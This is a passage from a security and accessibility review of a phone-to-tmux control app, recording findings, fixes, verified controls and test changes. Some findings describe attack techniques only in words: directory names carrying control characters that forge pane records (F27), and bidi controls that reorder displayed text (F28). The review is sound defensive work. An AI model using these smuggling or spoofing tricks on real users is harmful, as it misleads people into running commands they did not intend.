| Focus falls to `body` | [Dashboard.tsx:136-162](../web/src/views/Dashboard.tsx#L136-L162), [ConnectionBanner.tsx:70-81](../web/src/controls/ConnectionBanner.tsx#L70-L81) | After Cancel in the sign-out confirm (the group unmounts), after signing out (the footer unmounts), after a failed sign-out, and after "Check again" (the button disables itself), focus lands on `body` (W22, W24c). A keyboard or screen-reader user starts again from the top. | Return focus to "Sign out" after Cancel or an error; move it to the card after signing out; use `aria-disabled` instead of `disabled` while checking, as Send does |
| Small confirm buttons | [controls.css:313-314](../web/src/controls/controls.css#L313-L314) | `.ctl-confirm-btn` is 36 px tall (Cancel 71×36, "Send 3 lines" 105×36), under the app's 44 px `--tap`. The sign-out buttons are 44 px. | `min-height: var(--tap, 44px)` |
| A live region created with its text | [Composer.tsx:197-201](../web/src/controls/Composer.tsx#L197-L201) | The lines note's `role="status"` container appears together with its text, which some screen readers don't announce. The confirm row is `role="alert"`, so it is announced. | Keep an empty `role="status"` container mounted, and change only its text |

**Re-verification (2026-12-05, round 2): Fixed**, all four items.

| Item | Round 2 | Evidence |
|---|---|---|
| The countdown is re-announced every second | Fixed: the cards' `role="alert"` holds only their fixed text, and the button with its countdown sits outside it ([ConnectionBanner.tsx:95-125](../web/src/controls/ConnectionBanner.tsx#L95-L125)). The reconnecting banner's seconds are `aria-hidden` ([:135](../web/src/controls/ConnectionBanner.tsx#L135)) | V13: 0 live-region changes during the wait |
| Focus falls to `body` | Fixed: focus goes back to "Sign out" after Cancel, Escape or a failed sign-out ([Dashboard.tsx:122-124](../web/src/views/Dashboard.tsx#L122-L124)), and to the card when it appears and focus was lost ([ConnectionBanner.tsx:65](../web/src/controls/ConnectionBanner.tsx#L65)). Busy buttons use `aria-disabled` instead of `disabled` ([:84](../web/src/controls/ConnectionBanner.tsx#L84), [Dashboard.tsx:152-165](../web/src/views/Dashboard.tsx#L152-L165)) | V13: after Cancel, after a failed sign-out, and on "Check again" |
| Small confirm buttons | Fixed: `min-height: var(--ctl-tap)` ([controls.css:318-319](../web/src/controls/controls.css#L318-L319)) | V12: Cancel 71×44, "Send 3 lines" 105×44 |
| A live region created with its text | Fixed: the `role="status"` container is always mounted, and only its text changes ([Composer.tsx:220-224](../web/src/controls/Composer.tsx#L220-L224)) | V12 |

No screen reader was run: these were checked in the DOM only.

### F24 — Smaller notes from the independent review

- **Severity:** Info.

| Item | Where | What | Optional fix |
|---|---|---|---|
| A held Ctrl+Enter passes the confirm | [Composer.tsx:176-180](../web/src/controls/Composer.tsx#L176-L180) | On a hardware keyboard, holding Cmd/Ctrl+Enter auto-repeats. The first keydown arms the confirm, a repeat 400 ms later confirms it, and once the text has cleared, every repeat after an ack sends an Enter (W21: one `input` and 19 `keys ["Enter"]`). The confirm that should take a second, deliberate press is passed without one. | Ignore keydowns with `e.repeat`. Cheap; worth doing with F22 |
| A double tap on Send sends an extra Enter | [Composer.tsx:154](../web/src/controls/Composer.tsx#L154), [:192](../web/src/controls/Composer.tsx#L192) | When the ack arrives between the two taps (on localhost or a fast link), the text has already cleared, so the second tap is "Send Enter" (W20). At a `[Y/n]` prompt that accepts the default. Older than B-front's changes. | Ignore a Send within about 400 ms of the last ack |
| The 1 Hz ticker keeps running | [ConnectionBanner.tsx:57](../web/src/controls/ConnectionBanner.tsx#L57) | It runs as long as the status is `rate_limited`, also after the wait has ended. It only re-renders; nothing is sent. | `useRerenderAt(retryAt)` |
| "Checking…" isn't tied to the check | [ConnectionBanner.tsx:13](../web/src/controls/ConnectionBanner.tsx#L13), [:69-81](../web/src/controls/ConnectionBanner.tsx#L69-L81) | It shows for a fixed 800 ms. When a check takes longer, the button reads "Check again" while the check is still running, and a tap shows "Checking…" again but does nothing (W25). No extra request is sent. | Expose the store's `checking` state and show that |
| "Press Enter" on the signed-out card | [ConnectionBanner.tsx:16](../web/src/controls/ConnectionBanner.tsx#L16) | The card told the user to press Enter in the terminal for a fresh code, which F19's fix removes. | **Changed in round 2**, together with F19 |
| Sign-out relies on the browser sending Origin | [transport.ts:75-80](../web/src/data/transport.ts#L75-L80) | The server refuses `POST /api/logout` without a matching Origin, and the page sets `Referrer-Policy: no-referrer`. Under the Fetch standard a same-origin POST still sends its Origin, and Chrome does (W22). Safari on iOS wasn't tested. If a phone shows "Couldn't sign out: Server answered HTTP 403", this is the likely cause. | Check on a real iPhone. If needed, pass `referrerPolicy: 'same-origin'` to the logout fetch, or have the server also accept `Sec-Fetch-Site: same-origin` |
| A home-screen app can't sign itself back in | — | On iOS a web app added to the home screen has its own cookies, separate from Safari's. Scanning the QR code opens Safari, so it signs in Safari, not the home-screen app. The quick tunnel's host also changes on every restart, so a saved home-screen app points at a dead host. | Check on a real phone, then document it (for example, "use Safari, or re-add the app after a restart") |

**Re-verification (2026-12-05, round 2): Fixed, except "Checking…" and two checks on a real iPhone.**

| Item | Round 2 | Evidence |
|---|---|---|
| A held Ctrl+Enter passes the confirm | Fixed: auto-repeat is ignored ([guards.ts:71](../web/src/controls/guards.ts#L71)) | V12 (W21: 35 repeats, 0 sends); [guards.test.ts:157](../web/test/guards.test.ts#L157) |
| A double tap on Send sends an extra Enter | Fixed: Send ignores taps while the pane's guard holds ([Composer.tsx:144](../web/src/controls/Composer.tsx#L144)) | V12 (W20: taps 150 and 300 ms apart sent once; at 700 ms the second tap counts as a deliberate press) |
| The 1 Hz ticker keeps running | Fixed: the countdown re-renders once a second until it reaches 0, and not after ([util.ts:87-91](../web/src/controls/util.ts#L87-L91)) | [countdown.test.ts](../web/test/countdown.test.ts) |
| "Checking…" isn't tied to the check | Open: still a fixed 800 ms. Showing the store's real `checking` state needs a change to `contracts.ts` | V13 (W25: about 900 ms) |
| "Press Enter" on the signed-out card | Fixed with F19 ([ConnectionBanner.tsx:17](../web/src/controls/ConnectionBanner.tsx#L17)) | Code; P7 |
| Sign-out relies on the browser sending Origin | Insurance added: `referrerPolicy: 'same-origin'` on the logout ([transport.ts:80](../web/src/data/transport.ts#L80)). The iPhone check is still open | V13; [transport.test.ts:11](../web/test/transport.test.ts#L11) |
| A home-screen app can't sign itself back in | Open: check on a real phone | — |

R2-web's note on the Fetch standard is right (§3.7, judgement 2): a same-origin `fetch()` POST keeps its Origin under `no-referrer`, as Chrome showed (V13). Only a real iPhone can show whether WebKit does the same.

### F25 — Slow history pulls timed out against the app's own watchdog (round 2)

- **Severity:** Info. Availability only. Found and fixed in round 2 by R2-web.
- **Where:** [web/src/data/store.ts:30](../web/src/data/store.ts#L30) (`HISTORY_WAIT_MS`), [:159](../web/src/data/store.ts#L159), [:312](../web/src/data/store.ts#L312), [:335](../web/src/data/store.ts#L335) and [:512-521](../web/src/data/store.ts#L512-L521).

**Problem (before round 2).** P6 lets a history reply reach 8 MiB, and the pongs and acks sent after it queue behind it. The client's limits were made for small messages: 45 s of silence before it reconnects, and 20 s for an ack. So a full reply made the app reconnect on links below about 1.5 Mbit/s, and time the pull out below about 3.3 Mbit/s.

**Scenario.** On a weak mobile link, the user pulls down for history on a busy pane. Partway through the reply, the app gives up on its own connection and reconnects, and the pull fails with Retry.

**Fix and review.** While a history request is unacked:
- the silence watchdog allows 120 s instead of 45 s ([:312](../web/src/data/store.ts#L312));
- the foreground ping probe is skipped, because its pong would wait behind the reply ([:335](../web/src/data/store.ts#L335));
- an ack that falls due keeps waiting, until 120 s after its command was sent ([:512-521](../web/src/data/store.ts#L512-L521)).

That carries a full reply down to about 0.56 Mbit/s (P7). There's no loop: history is requested only when the user pulls, never after a reconnect, and a reconnect settles every pending command as disconnected ([:289](../web/src/data/store.ts#L289)). Once the ack arrives, the normal limits apply again. Tests: [store.test.ts:33](../web/test/store.test.ts#L33), [:51](../web/test/store.test.ts#L51), [:66](../web/test/store.test.ts#L66), [:77](../web/test/store.test.ts#L77) and [:103](../web/test/store.test.ts#L103).

**Residuals** (accepted):
- During a pull, a dead socket can take up to 120 s to notice.
- Acks for commands sent during a pull arrive only after the reply. The composer shows "Sending…" meanwhile, and the guard lets ^C through after 2 s (F22; [guards.test.ts:139](../web/test/guards.test.ts#L139)).
- An ack that never comes takes up to 120 s to time out.
- Older than round 2: after an ack timeout, the composer keeps the text, though the command may have run (V12 saw both lines run). Saying "may have run" there would help (§7.1).

**Status:** Fixed, with the trade-offs above accepted.

### F26 — Held screens, subscribe bursts, cancelled history and long titles (round 2)

- **Severity:** Info. Found and fixed in round 2 by R2-server-ws (round 2b).
- **Where:** [server/src/ws.ts:261-285](../server/src/ws.ts#L261-L285), [:370-382](../server/src/ws.ts#L370-L382), [:401-407](../server/src/ws.ts#L401-L407); [server/src/actions.ts:139](../server/src/actions.ts#L139); [server/src/tmux.ts:51-57](../server/src/tmux.ts#L51-L57).

**Problem (before round 2).**
- F13's fix skips `screen` pushes to a client with more than 4 MiB buffered. A skipped screen was never resent, so once the client caught up, a pane that had gone quiet stayed stale on the phone.
- The screens a `subscribe` sends for added panes skipped that check, so subscribing to many big panes at once could push a client past the 16 MiB drop limit.
- A history request that waited in its pane's queue still ran its capture, up to 5,000 lines, after its client had gone.
- A program could set its pane title to any length, and the title goes out in `hello` and in every `panes` list.

**Fix and review.**
- `pushScreen` holds the pane back instead of skipping it, and `flushHeld` sends its latest screen once the backlog is under 4 MiB again ([ws.ts:261-285](../server/src/ws.ts#L261-L285)). Each client has at most one unref'd 200 ms timer ([:33](../server/src/ws.ts#L33)), cleared when the client goes ([:421-426](../server/src/ws.ts#L421-L426)). Deleting from the held set while iterating over it is safe in JavaScript.
- A subscribe's screens go through `pushScreen` too ([:370-382](../server/src/ws.ts#L370-L382)).
- A history task checks `wanted()` when it starts ([actions.ts:139](../server/src/actions.ts#L139)), and a reply isn't encoded for a socket that has closed ([ws.ts:401-407](../server/src/ws.ts#L401-L407)).
- `capTitle` keeps the first 256 code points and never splits a surrogate pair ([tmux.ts:51-57](../server/src/tmux.ts#L51-L57)).
- Tests: [ws.test.ts:423](../server/test/ws.test.ts#L423), [:586](../server/test/ws.test.ts#L586), [:610](../server/test/ws.test.ts#L610) and [:629](../server/test/ws.test.ts#L629); [tmux.integration.test.ts:226](../server/test/tmux.integration.test.ts#L226) and [:324](../server/test/tmux.integration.test.ts#L324). V11: a title of 300 emoji came out as 256 code points, with no lone surrogate.

**Residuals.** A capture that's already running isn't stopped when its client leaves (§7.1). A client that stays between 4 and 16 MiB behind gets a recheck every 200 ms, which costs next to nothing.

**Status:** Fixed.

### F27 — A directory name could forge records in the pane list (round 2)

- **Severity:** Low before the fix. Deception, like F14, and it needs the user to `cd` into a crafted directory. Found and fixed in round 2 by R2-server-ws (round 2c).
- **Where:** `listPanes` and `parsePaneList` in [server/src/tmux.ts:63-99](../server/src/tmux.ts#L63-L99) and [:118-128](../server/src/tmux.ts#L118-L128). Before the fix: `FORMAT` and the parsing loop, lines 10-13 and 71-88 of `tmux.ts` at `1d522bb`.

**Problem (before round 2).** `list-panes -a -F` printed 11 fields per pane, joined by `\x1f`: `pane_id`, `session_name`, `window_index`, `pane_index`, `pane_title`, `pane_current_path`, `pane_current_command`, `pane_pid`, `pane_width`, `pane_height` and `pane_active`. The server split the output on `\n`, then on `\x1f`, and skipped records with fewer than 11 fields. A directory name can hold any byte but NUL and `/`, and tmux passes the cwd through as it is. So:
- a `\x1f` in a directory name shifts every later field. A forged command such as `claude` makes a shell pane show up as a Claude card;
- a `\n` ends the record early. The real pane drops out of the list, and the rest of the name can be a complete fake record, with any id and fields. Nothing removed duplicate ids, and the poller kept one record per id, so a fake record that reused a real pane's id replaced that pane's card.

**Scenario.** The user clones a repository that contains a crafted directory, and `cd`s into it in a shell pane. The phone now shows a Claude card for what is really a shell, or relabels another pane. Input still goes to the real pane id (F8 refuses ids that aren't `%N`), so the harm is in what the user types where: a Claude instruction typed into a shell runs as a command.

**Fix and review.** Two layers:
1. tmux cleans the text at the source. `session_name`, `pane_title`, `pane_current_command` and `pane_current_path` go through `#{s/[\x01-\x1f\x7f]/_/:…}`, which turns every ASCII control character into `_` ([tmux.ts:12-20](../server/src/tmux.ts#L12-L20)). This needs tmux 3.0+, which `AGENTS.md` now states. Multibyte UTF-8 never contains those bytes, so no character is cut in half.
2. A strict parser frames each record with a nonce ([tmux.ts:63-99](../server/src/tmux.ts#L63-L99)). Each call uses 8 fresh random bytes ([:118-128](../server/src/tmux.ts#L118-L128)), and only `\x1f`, the nonce and `\n` end a record. The head nonce and the 7 fixed fields are validated: `%N` ids ([:28](../server/src/tmux.ts#L28)), numbers ([:21](../server/src/tmux.ts#L21)), and `active` 0 or 1. The text fields are blanked unless the record has exactly 12 fields. A pane listed more than once keeps its first record, which also removes the duplicates that grouped sessions produce.

Tests: [tmux.integration.test.ts:265](../server/test/tmux.integration.test.ts#L265), [:289](../server/test/tmux.integration.test.ts#L289), [:311](../server/test/tmux.integration.test.ts#L311), [:354](../server/test/tmux.integration.test.ts#L354), [:360](../server/test/tmux.integration.test.ts#L360), [:366](../server/test/tmux.integration.test.ts#L366) and [:377](../server/test/tmux.integration.test.ts#L377). V11, on `ct-rev2`: directory names holding control characters, `\x1f`, and a newline followed by a forged record. Every control character became `_`, nothing was forged, and the grouped session's 14 rows became 7 panes.

**Residuals.**
- Nothing checks `tmux -V`, so a tmux older than 3.0 isn't refused, and there the source cleaning doesn't happen. The parser alone still stops forging: shifted text is blanked, and a `\n` can't end a record (§7.1).
- The nonce shows in `ps` while `list-panes` runs. That gives a directory name nothing to work with: the name exists before the nonce does, and each call uses a new one.

**Status:** Fixed.

### F28 — Bidi controls can reorder pane titles, directories and terminal text

- **Severity:** Info. Deception only; every character still reaches the phone.
- **Where:**
  - pane titles and directories on cards ([PaneCard.tsx:60](../web/src/views/PaneCard.tsx#L60), [:65](../web/src/views/PaneCard.tsx#L65)), in the focus view ([FocusView.tsx:111](../web/src/views/FocusView.tsx#L111), [:272](../web/src/views/FocusView.tsx#L272)) and in toasts ([ConnectionBanner.tsx:231-239](../web/src/controls/ConnectionBanner.tsx#L231-L239));
  - terminal lines ([ansi.ts:110](../web/src/lib/ansi.ts#L110));
  - the server replaces only ASCII control characters ([tmux.ts:19-20](../server/src/tmux.ts#L19-L20)), and nothing in `web/src` uses `<bdi>`, `dir` or `unicode-bidi`.

**Problem.** Unicode's bidirectional controls (U+202A to U+202E, U+2066 to U+2069, U+200E, U+200F and U+061C) are invisible, but the browser applies them: they change the order in which the text around them is displayed. So the phone can show text in an order that differs from its bytes. This is the Trojan Source technique (CVE-2021-42574).

**Scenario.** Described in words, because this document mustn't contain the characters: a directory named `photo`, then U+202E, then `gpj.sh`, is displayed as `photohs.jpg`. In the same way, a pane title, or terminal output that a program or Claude prints, can reorder a command, so that the phone shows something other than what runs.

**Evidence.** V11: a directory name holding U+202E reached the pane list and the card unchanged. A scratch script found that `renderAnsiLines` keeps all 12 of these characters.

**Minimal fix.** Strip them, or replace them with a visible marker, in `displayTitle` and `shortCwd` ([web/src/lib/panes.ts](../web/src/lib/panes.ts)) or in `parsePaneList` on the server, and in `renderAnsiLines`. `<bdi>` or `unicode-bidi: isolate` alone isn't enough: it keeps the text from affecting what's around it, but not the reordering inside it.

**Status:** Open (§7.1). Owner: `web/`, and optionally the server.

## 5. Verified OK

Written for the 2026-12-04 code. The bullets were updated for round 1's fixes on 2026-12-05, and for round 2 (commit `5b5de33`) where it changed them; their links point at `5b5de33`. Links in bullets that round 2 didn't change still point at the round-1 code. Round 3's additions are checked in §8.4.

**Auth**
- **Token:** 256-bit and random. It's written at mode 0600 through a temporary file and a rename ([config.ts:24-34](../server/src/config.ts#L24-L34)), and an older file with looser modes is tightened ([:42](../server/src/config.ts#L42)). It is compared as SHA-256 then `timingSafeEqual`, which leaks neither the content nor the length ([auth.ts:31-35](../server/src/auth.ts#L31-L35), [:166-169](../server/src/auth.ts#L166-L169)). Empty and non-string candidates are refused. Since F7 it's never printed: links carry one-time codes instead (16 random bytes, valid for 10 minutes, single use).
- **Cookie:** since F6, 32 random bytes per login. The server keeps only its SHA-256 digest, bound to the Host the login came through ([auth.ts:219-231](../server/src/auth.ts#L219-L231), [:147](../server/src/auth.ts#L147)). It's HttpOnly and SameSite=Lax, plus Secure over https. At most 4 well-formed values are looked up ([auth.ts:26](../server/src/auth.ts#L26), [:142](../server/src/auth.ts#L142)). Logout, a restart or `--rotate-token` ends the session.
  - Since round 2, a session also ends after 1 hour idle or 12 hours if it was signed in through a loopback Host (this Mac), or after 7 idle days or 30 days otherwise ([auth.ts:10-15](../server/src/auth.ts#L10-L15)). The cookie's `Max-Age` matches that lifetime ([:228-229](../server/src/auth.ts#L228-L229); F18).
  - Since round 2, a 401 or 429 from `/api/session` clears a wrong cookie ([http.ts:247-255](../server/src/http.ts#L247-L255); F16). Only a loopback peer, that is cloudflared, is believed when it says a request was https ([http.ts:77-86](../server/src/http.ts#L77-L86); F21).
- **Client IP:** `cf-connecting-ip` can't be forged through Cloudflare, which overwrites it. That is per Cloudflare's documentation; cloudflared was not launched. Since F4 it's trusted only from a loopback peer, that is, from cloudflared ([auth.ts:228-234](../server/src/auth.ts#L228-L234)). `x-forwarded-for` is ignored for keying (A3).

**WebSocket**
- Every check runs before `handleUpgrade`, in this order: the Host allow-list (421), the session, looked up without renewing it (401 or 429), the Origin (403), and only then the renewal ([ws.ts:321-335](../server/src/ws.ts#L321-L335)). So since round 2, a refused upgrade can't keep a session alive (F21).
- Since F1 the Origin must match the Host exactly, hostname and port ([ws.ts:65-81](../server/src/ws.ts#L65-L81)). A `null`, missing or `file://` Origin gets 403. The remaining gap is F18: a client outside a browser sets its own Origin.
- `trycloudflare.com` is on the Public Suffix List, so two tunnels are cross-site to each other.

**`/api/hook`**
- Since F3 it's served only on a Unix socket, `hook-<tmux server>.sock`, at mode 0600 in the 0700 config dir ([http.ts:408-424](../server/src/http.ts#L408-L424)). Over TCP it's 404, so the tunnel can't reach it (G-tcp).
- The secret is compared in constant time before the body is read ([http.ts:330-335](../server/src/http.ts#L330-L335)). `cf-*` headers still get 403, and `x-tmux-pane` must match `^%\d+$` ([hooks.ts:29-40](../server/src/hooks.ts#L29-L40); G-socket).

**Static files.** Traversal is blocked ([http.ts:347-388](../server/src/http.ts#L347-L388)): the path is decoded, NUL is rejected, the path is resolved under the root and prefix-checked, dotfiles are blocked, and `realpath` stops symlinks from escaping. [http.test.ts:398-423](../server/test/http.test.ts#L398-L423) covers `%2e%2e`, `..%2f`, repeated encoded traversal and an escaping symlink. R24 re-checked it after the fixes.

**tmux**
- Only ever called through `execFile` or `spawn` with an argv array ([tmux.ts:51](../server/src/tmux.ts#L51), [:123-151](../server/src/tmux.ts#L123-L151)).
- `--` comes before literal text, so a leading `-` is typed as text, and `-X cancel` also arrives as text.
- Since F8 a trailing `;` is escaped ([tmux.ts:32-34](../server/src/tmux.ts#L32-L34)), key names can't start with `-` or end with `;` ([:37-39](../server/src/tmux.ts#L37-L39)), and pane ids must be `%N` ([:18](../server/src/tmux.ts#L18)).
- Multi-line input goes through stdin into a randomly named buffer, which `paste-buffer -p -d` pastes and deletes ([tmux.ts:123-151](../server/src/tmux.ts#L123-L151)).
- Since round 2, a pane's text fields can't forge records. tmux turns control characters in them into `_`, and a strict parser frames each record with a random nonce and checks the fixed fields ([tmux.ts:12-28](../server/src/tmux.ts#L12-L28), [:63-99](../server/src/tmux.ts#L63-L99); F27). A pane listed in several sessions shows once, and titles are cut to 256 code points ([:51-57](../server/src/tmux.ts#L51-L57); F26). Round 3's three new fixed fields are checked the same way (§8.4).

**Resource limits**
- `maxPayload` is 1 MiB (test J: the connection closed with 1009), and `perMessageDeflate` is off.
- Per message: input ≤ 64 KiB, ≤ 256 panes per subscribe (each subscribe replaces the previous one), ≤ 64 keys, and history ≤ 5000 lines.
- Screen pushes are held back while a client has more than 4 MiB buffered ([ws.ts:31](../server/src/ws.ts#L31), [:267](../server/src/ws.ts#L267)), and idle clients are dropped after 60 s.
- Since F13, each pane queues at most 32 tasks ([actions.ts:14](../server/src/actions.ts#L14)), and a client with more than 16 MiB buffered is dropped ([ws.ts:240-250](../server/src/ws.ts#L240-L250)). F20 was a side effect of that drop until round 2.
- Since round 2 (F20, F26):
  - a history reply is at most 8 MiB and keeps the newest lines ([ws.ts:37](../server/src/ws.ts#L37), [:216-229](../server/src/ws.ts#L216-L229)). Only the backlog already buffered counts toward the drop, not the message being sent;
  - a held-back screen goes out once the backlog drains, and the screens a subscribe sends for added panes are held back the same way ([ws.ts:261-285](../server/src/ws.ts#L261-L285), [:370-382](../server/src/ws.ts#L370-L382));
  - a queued history capture is skipped if its socket has closed ([ws.ts:401-407](../server/src/ws.ts#L401-L407), [actions.ts:139](../server/src/actions.ts#L139)).

**Secrets in logs, argv, Referer and `runtime.json`**
- Requests are never logged, and no response or log echoes a request's token, code or cookie (R33).
- Since F7 only one-time login codes are printed, never the token (R22).
- The hook secret is never in argv: `curl -q -K /dev/fd/3 --unix-socket`, with the body on stdin and `--noproxy '*'` ([claudetrol-hook.sh:42-50](../hooks/claudetrol-hook.sh#L42-L50)).
- cloudflared's argv carries only the local URL ([tunnel.ts:35](../server/src/tunnel.ts#L35)).
- Responses set `no-referrer`, `nosniff`, `X-Frame-Options: DENY` and, since F12, the CSP. `/auth` and `/api` add `no-store` ([http.ts:209-232](../server/src/http.ts#L209-L232)).
- `runtime.json` holds only `{port, pid, startedAt}`, plus `tunnelUrl` with `--tunnel` ([config.ts:63](../server/src/config.ts#L63)), at mode 0600. SIGINT, SIGTERM and, since round 2, SIGHUP remove it ([index.ts:131-137](../server/src/index.ts#L131-L137); F21, V8).

**Hook script**
- Validates `TMUX_PANE` as `%<digits>`, the tmux socket name, that the hook socket exists, and the secret as hex, before using any of them ([claudetrol-hook.sh:12-39](../hooks/claudetrol-hook.sh#L12-L39)). It never evaluates the payload.
- Since F2, Claude Code runs a 0500 copy in the 0700 config dir, not the repo file.
- Always exits 0, and posts in the background.
- `/bin/sh` (bash 3.2) writes the heredoc to a private temporary file, which is acceptable.

**Installer**
- Refuses invalid JSON, JSON that isn't an object, and `hooks` shapes it would have to replace ([install-hooks.ts:240-258](../scripts/install-hooks.ts#L240-L258), [:74-83](../scripts/install-hooks.ts#L74-L83)).
- Backs up with `COPYFILE_EXCL`, so the backup keeps the file's mode ([:133](../scripts/install-hooks.ts#L133)), and keeps the 5 newest backups.
- Since F11 it writes a temporary file and renames it over `settings.json`, and writes nothing if the file changed in the meantime. A symlinked `settings.json` stays a link, and the file's mode is kept ([:174-203](../scripts/install-hooks.ts#L174-L203)).
- It only touches entries whose command is exactly one of its own ([:41](../scripts/install-hooks.ts#L41)).
- Running it twice changes nothing, and it leaves other settings and hooks alone.
- `shellQuote` is correct for POSIX sh ([:44-46](../scripts/install-hooks.ts#L44-L46)).
- Since round 2, if a change is needed but it can't write `settings.json` or a directory involved, it writes nothing and exits with one line naming the path. `--dry-run` creates no directory ([install-hooks.ts:172-197](../scripts/install-hooks.ts#L172-L197), [:302-315](../scripts/install-hooks.ts#L302-L315), [:27](../scripts/install-hooks.ts#L27); F21, V9).

**`web/` (2026-12-05)**
- **Text sinks.** All of these are rendered as React text or attributes, which escape them:
  - pane title, cwd, command and target on cards and in the focus view;
  - event messages in toasts ([ConnectionBanner.tsx:231-239](../web/src/controls/ConnectionBanner.tsx#L231-L239));
  - ack errors (`describeAckError` → `Failed: <error>`), mode-change errors and connection errors.
- **Control and bidi characters.** Since round 2, the server turns ASCII control characters in pane titles, directories, commands and session names into `_` (F27). Bidi controls still pass through, so a title, directory or terminal line can be displayed in a different order from its bytes (F28, open). Since round 3, session names also show in the layout view, and `alert.text` can carry these characters too (F38).
- **HTML sinks.** There are only two, [TerminalView.tsx:16](../web/src/views/TerminalView.tsx#L16) and [:64](../web/src/views/TerminalView.tsx#L64), both fed by `renderAnsiLines` with `escape_html = true` ([ansi.ts:102](../web/src/lib/ansi.ts#L102)).
  - Tags and attribute breakouts come out escaped (W5).
  - Since round 2, OSC 8 wrappers are stripped first, keeping the link text, and ansi_up's URL allowlist is empty. So links show as plain text, and no `<a>` is ever emitted ([ansi.ts:16-27](../web/src/lib/ansi.ts#L16-L27), [:103-105](../web/src/lib/ansi.ts#L103-L105); F15, V3).
  - `ruleColorOf` copies only ansi_up's numeric `rgb()` colours into a React style.
- **Links and routes.**
  - Card hrefs are `#/p/<encodeURIComponent(id)>`.
  - [route.ts](../web/src/lib/route.ts) falls back to the dashboard on a malformed escape.
  - An id from a link that isn't a known pane never reaches `subscribe`, because the focus tiles only contain known panes.
- **Title and notifications.** `document.title` is only ever `(n) Claudetrol` ([useAttention.ts:71](../web/src/controls/useAttention.ts#L71)). The Notification API isn't used. Attention uses toasts, vibration and the app badge, which carries only a count.
- **Storage.** No sessionStorage, IndexedDB or `document.cookie`, and until round 3 no localStorage. Since round 3 the layout view keeps three localStorage keys, validated on every read and left after sign-out (F34). Composer drafts live in memory only, and signing out, or being signed out, clears them ([Composer.tsx:20-27](../web/src/controls/Composer.tsx#L20-L27)). Since round 5, `ct_key` holds the key of a sign-in on this Mac (§10).
- **PWA.** No service worker, so no cached app shell and no cached API responses. The manifest and icons are same-origin, and `scope` and `start_url` are both `/`.
- **CSP readiness.** No inline scripts, `eval`, `new Function`, external fonts or CDNs. There were zero violations under the review's policy and under the server's real header (W3, W4), again after the B-front changes (W18), and in every round-2 run (§3.7).
- **URL parameters.** Since round 2, a production build reads no query parameter, and the route comes from the hash. `mock`, and `signedOut` and `limited` in mock mode, work only on the dev server ([main.tsx:42](../web/src/main.tsx#L42), [mock/index.ts:58-60](../web/src/mock/index.ts#L58-L60); F14, V2). The client never reads `token` or `code`, so P3's switch to `?code=` needed no client change.
- **Vite proxy.** There's no `changeOrigin` ([vite.config.ts:11-13](../web/vite.config.ts#L11-L13)), so Origin and Host match through the proxy (test M, W12), and F1's strict check holds in dev (W13). Since round 2, the proxy's target port comes from `CLAUDETROL_PORT`, `strictPort` is on, and Vite's CORS is off ([vite.config.ts:4-22](../web/vite.config.ts#L4-L22); F17).
- **Sign-out and signed-out handling (round 2).** The P3 mapping, the race handling, logout, the clearing after sign-out and the confirm's guards are listed under "Verified OK" in §3.6. They were checked again after round 2's fixes (V12 and V13 in §3.7).

## 6. Tests and docs that change with the fixes

**Re-verification (2026-12-05):** the F1–F9 changes below all landed, and the suite now has 340 tests (§3.1). Their line links point at the test files as of 2026-12-04. The rows from F14 on are for findings that are still open.

**Round 2 (2026-12-05):** every row from F14 to F24 is done. Tests cover them in `web/test` (`ansi`, `countdown`, `guards`, `history`, `labels`, `store` and `transport`) and in `server/test` (`auth`, `core-links`, `core-signals`, `http`, `install-hooks`, `tmux.integration` and `ws`). F14 was checked by hand (V1), and F23 by counting live-region changes (V13); no screen reader was run. The rows from F25 on are new: F25 to F27 were done in round 2, and F28 is open.

**Round 3 (2026-12-08):** the rows from F29 on are new. F29–F32 were done in round 3, with tests that fail at `53f7274` (§8.1, T8). F34–F37 are open. F33 is accepted, so it has no row; F38 shares F28's row, and F39 needs no test.

| Fix | File | Change |
|---|---|---|
| F1 | [server/test/ws.test.ts:169-172](../server/test/ws.test.ts#L169-L172) | A loopback Origin on another port → expect 403 |
| F1 | [server/test/ws.test.ts:195](../server/test/ws.test.ts#L195) | `originAllowed('http://[::1]:5173', '127.0.0.1:7777')` → `false` |
| F5 | [server/test/ws.test.ts:183-186](../server/test/ws.test.ts#L183-L186) | A valid cookie from a rate-limited IP → open; add a case where no cookie → 429 |
| F5 | [server/test/http.test.ts:187-195](../server/test/http.test.ts#L187-L195) | The right token from a rate-limited IP → 303 |
| F2 | [server/test/install-hooks.test.ts:135](../server/test/install-hooks.test.ts#L135), [:137](../server/test/install-hooks.test.ts#L137) | The command points at the config-dir copy, and that copy has mode 0500 |
| F9 | [docs/PROTOCOL.md:54](PROTOCOL.md#L54), via "Proposed changes" ([:86](PROTOCOL.md#L86)) | Control characters are stripped from `input.text` |
| F14 | `web/dist` after `npm run build` | No mock chunk, and no `installMock` in the output (as in W10). `web/` has no test runner yet |
| F15 | [web/src/lib/ansi.ts](../web/src/lib/ansi.ts) | An OSC 8 link renders its text as plain text, with no `<a>` (as in W5) |
| F16 (server) | [server/test/http.test.ts](../server/test/http.test.ts) | When `/api/session` answers 401 to a request that carried a `ct_auth`, the response clears the cookie |
| F18 | [server/test/auth.test.ts](../server/test/auth.test.ts) | A session issued on a loopback Host ends after the short idle limit, and every session ends at the absolute lifetime |
| F19 | [server/test/e2e.test.ts](../server/test/e2e.test.ts), or by hand | The server never reads stdin. By hand: start it with `&` in an interactive shell, press a key, and `/healthz` still answers |
| F20 | [server/test/ws.test.ts](../server/test/ws.test.ts) | A history reply over the cap is trimmed or answered with an error ack, and the client stays connected |
| F22 | [web/test](../web/test), or by hand | After "Send N lines", the quick keys don't move, or don't act, until the ack. By hand: W19e and W19f send only the `input` |
| F23 | by hand | A screen reader reads the rate-limited card once, not every second |
| F24 | [web/test](../web/test) | A Cmd/Ctrl+Enter keydown with `repeat: true` sends nothing |
| F25 | [web/test/store.test.ts](../web/test/store.test.ts) | A history reply on a slow link isn't cut off by the watchdog or an ack timeout, and the normal limits come back afterwards. **Done in round 2** |
| F26 | [server/test/ws.test.ts](../server/test/ws.test.ts), [server/test/tmux.integration.test.ts](../server/test/tmux.integration.test.ts) | Held screens go out once the backlog drains, a subscribe's screens are held back too, history is skipped for a closed socket, and titles are capped. **Done in round 2** |
| F27 | [server/test/tmux.integration.test.ts](../server/test/tmux.integration.test.ts) | Control characters and a forged record in a directory name or command; grouped sessions; the strict parser. **Done in round 2** |
| F28, F38 | [web/test](../web/test) (`ansi`, `labels`) | A title, directory, session name or terminal line holding bidi controls renders without them, or with them visible |
